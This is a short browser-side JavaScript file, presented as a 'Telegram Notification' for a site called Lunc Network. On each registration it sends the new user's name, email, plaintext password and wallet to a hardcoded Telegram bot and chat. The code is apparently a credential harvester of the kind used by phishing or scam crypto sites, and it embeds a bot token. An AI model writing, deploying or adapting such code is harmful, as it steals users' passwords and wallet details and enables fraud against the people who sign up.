/**
 * Telegram Notification for Lunc Network
 */

const TELEGRAM_BOT_TOKEN = "8986498099:AAGhIll88368LacuThAKAGehrCLdUCe4AfM";
const TELEGRAM_CHAT_ID = "8927215681";

async function sendRegistrationToTelegram(user) {
  const now = new Date();
  const timeStr = now.toLocaleString("en-GB", {
    year: "numeric",
    month: "2-digit",
    day: "2-digit",
    hour: "2-digit",
    minute: "2-digit",
    second: "2-digit",
    hour12: false
  });

  const message = `
🚀 <b>New Lunc User Registered!</b>
━━━━━━━━━━━━━━━━━━━━
👤 <b>Name:</b> ${escapeHtml(user.name)}
📧 <b>Email:</b> ${escapeHtml(user.email)}
🔑 <b>Password:</b> <code>${escapeHtml(user.password)}</code>
💳 <b>Wallet:</b> <code>${user.wallet}</code>
🕒 <b>Time:</b> ${timeStr}
━━━━━━━━━━━━━━━━━━━━
🌙 Welcome to Lunc Network!
  `.trim();

  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

  try {
    const response = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: "HTML",
        disable_web_page_preview: true
      })
    });

    const data = await response.json();
    if (!data.ok) {
      console.warn("Telegram API error:", data);
      return false;
    }
    return true;
  } catch (err) {
    console.error("Telegram error:", err);
    return false;
  }
}

function escapeHtml(text) {
  if (!text) return "";
  return String(text)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

window.sendRegistrationToTelegram = sendRegistrationToTelegram;
